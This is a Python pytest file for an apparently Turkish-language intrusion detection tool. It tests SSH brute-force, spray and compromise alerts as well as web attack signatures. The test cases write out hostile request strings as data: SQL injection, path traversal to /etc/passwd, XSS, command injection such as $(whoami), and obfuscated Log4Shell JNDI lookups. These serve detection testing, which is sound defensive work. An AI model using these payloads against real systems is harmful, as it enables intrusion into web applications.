from datetime import UTC, datetime, timedelta

import pytest

from izsur.config import Config
from izsur.detectors import analyze, risk_scores
from izsur.models import AuthEvent, Severity, WebEvent
from izsur.signatures import match_signatures

T0 = datetime(2026, 3, 14, 2, 0, tzinfo=UTC)
IP = "203.0.113.5"


def ssh(second, kind="failed", user="root", ip=IP, method="password", **extra):
    time = T0 + timedelta(seconds=second)
    raw = f"{kind} {user} {second}"
    return AuthEvent(time, "web01", kind, user, raw, ip=ip, method=method, **extra)


def web(target="/", status=404, second=0, agent="Mozilla/5.0"):
    time = T0 + timedelta(seconds=second)
    return WebEvent(time, IP, "GET", target, status, "", agent, f"{second} {target}")


def rules(events, config=None):
    return [alert.rule for alert in analyze(events, config or Config())]


def test_threshold_boundary():
    assert rules([ssh(i) for i in range(4)]) == []
    assert rules([ssh(i) for i in range(5)]) == ["SSH-KABA-KUVVET"]


def test_slow_failures_outside_window_are_ignored():
    assert rules([ssh(i * 200) for i in range(20)]) == []


def test_long_attack_is_one_alert_and_separate_attacks_are_two():
    long = [ssh(i * 10) for i in range(200)]
    [alert] = analyze(long, Config())
    assert (alert.count, alert.severity) == (200, Severity.YUKSEK)
    assert (
        rules([ssh(i) for i in range(5)] + [ssh(9000 + i) for i in range(5)])
        == ["SSH-KABA-KUVVET"] * 2
    )


def test_event_order_does_not_matter():
    assert rules([ssh(i) for i in reversed(range(6))]) == ["SSH-KABA-KUVVET"]


def test_spray_versus_guessing():
    assert rules([ssh(i, user=f"u{i}") for i in range(6)]) == ["SSH-SPREY"]
    assert rules([ssh(i, user=f"u{i % 5}") for i in range(40)]) == ["SSH-KABA-KUVVET"]


def test_login_after_attack_is_critical():
    alerts = analyze([ssh(i) for i in range(6)] + [ssh(60, "accepted", "admin")], Config())
    assert (alerts[0].rule, alerts[0].severity) == ("SSH-ELE-GECIRME", Severity.KRITIK)


@pytest.mark.parametrize(
    "login",
    [
        ssh(60, "accepted", ip="192.0.2.9"),  # başka IP
        ssh(60, "accepted", method="publickey"),  # parola tahminiyle ilgisiz
        ssh(9000, "accepted"),  # izleme süresi dışında
        ssh(-5, "accepted"),  # saldırıdan önce
    ],
)
def test_unrelated_login_is_not_compromise(login):
    assert rules([ssh(i) for i in range(6)] + [login]) == ["SSH-KABA-KUVVET"]


def test_typo_then_login_is_quiet():
    assert rules([ssh(0), ssh(5, "accepted")]) == []


def test_account_change_escalates_only_after_compromise():
    change = ssh(120, "group_added", "destek", ip=None, group="sudo")
    [alone] = analyze([change], Config())
    assert (alone.severity, alone.ip) == (Severity.ORTA, None)
    chain = analyze([ssh(i) for i in range(6)] + [ssh(60, "accepted"), change], Config())
    linked = next(alert for alert in chain if alert.rule == "HESAP-YETKI")
    assert (linked.severity, linked.ip) == (Severity.KRITIK, IP)


def test_ordinary_group_is_ignored():
    assert rules([ssh(0, "group_added", "a", ip=None, group="plugdev")]) == []


@pytest.mark.parametrize(
    ("target", "rule"),
    [
        ("/p?id=1%27%20OR%20%271%27=%271", "WEB-SQLI"),
        ("/p?id=1+UNION/**/SELECT+a,b+FROM+c", "WEB-SQLI"),
        ("/p?id=1+and+1=1", "WEB-SQLI"),
        ("/p?id=1;SELECT+pg_sleep(5)", "WEB-SQLI"),
        ("/f?n=../../../../etc/passwd", "WEB-TRAVERSAL"),
        ("/f?n=%252e%252e%252f%252e%252e%252fx", "WEB-TRAVERSAL"),
        ("/s?q=%3CsCript%3Ealert(1)", "WEB-XSS"),
        ("/s?q=%3Cimg%20src=x%20onerror=alert(1)%3E", "WEB-XSS"),
        ("/ping?h=1.1.1.1;cat%20/x", "WEB-CMDI"),
        ("/ping?h=$(whoami)", "WEB-CMDI"),
        ("/?x=${jndi:ldap://h/a}", "WEB-LOG4SHELL"),
    ],
)
def test_attack_signatures(target, rule):
    assert rule in [signature.rule for signature in match_signatures(web(target))]


@pytest.mark.parametrize(
    "target",
    [
        "/p?a=1&id=5&cat=3",
        "/s?q=union+select+shoes",
        "/s?q=rock+and+roll",
        "/s?q=O%27Reilly+and+sons",
        "/s?q=R%26D+department",
        "/s?q=1+%3C+2",
        "/blog/how-to-sleep-better",
        "/docs/javascript:void",
        "/a/../b",
    ],
)
def test_benign_requests_do_not_match(target):
    assert match_signatures(web(target)) == []


def test_log4shell_in_user_agent():
    [signature] = match_signatures(web(agent="${${lower:j}ndi:ldap://x}"))
    assert signature.rule == "WEB-LOG4SHELL"


def test_web_severity_depends_on_response():
    target = "/f?n=../../etc/passwd"
    assert analyze([web(target, 403)], Config())[0].severity == Severity.ORTA
    assert analyze([web(target, 200)], Config())[0].severity == Severity.YUKSEK


def test_directory_scan_counts_distinct_paths():
    assert rules([web(f"/{i}", second=i) for i in range(20)]) == ["WEB-DIZIN-TARAMA"]
    assert rules([web("/favicon.ico", second=i) for i in range(50)]) == []
    assert rules([web(f"/{i}", second=i * 30) for i in range(50)]) == []


def test_trusted_network_is_skipped():
    config = Config(guvenilir_aglar=("203.0.113.0/24",))
    assert rules([ssh(i) for i in range(9)], config) == []


def test_risk_score_is_capped_and_repeats_do_not_add_up():
    events = [ssh(i) for i in range(5)] + [ssh(9000 + i) for i in range(5)]
    assert risk_scores(analyze(events, Config())) == [(IP, 25, 2)]
    events += [ssh(9010, "accepted"), web("/?q=<script>", 200)]
    assert risk_scores(analyze(events, Config()))[0][1] == 100
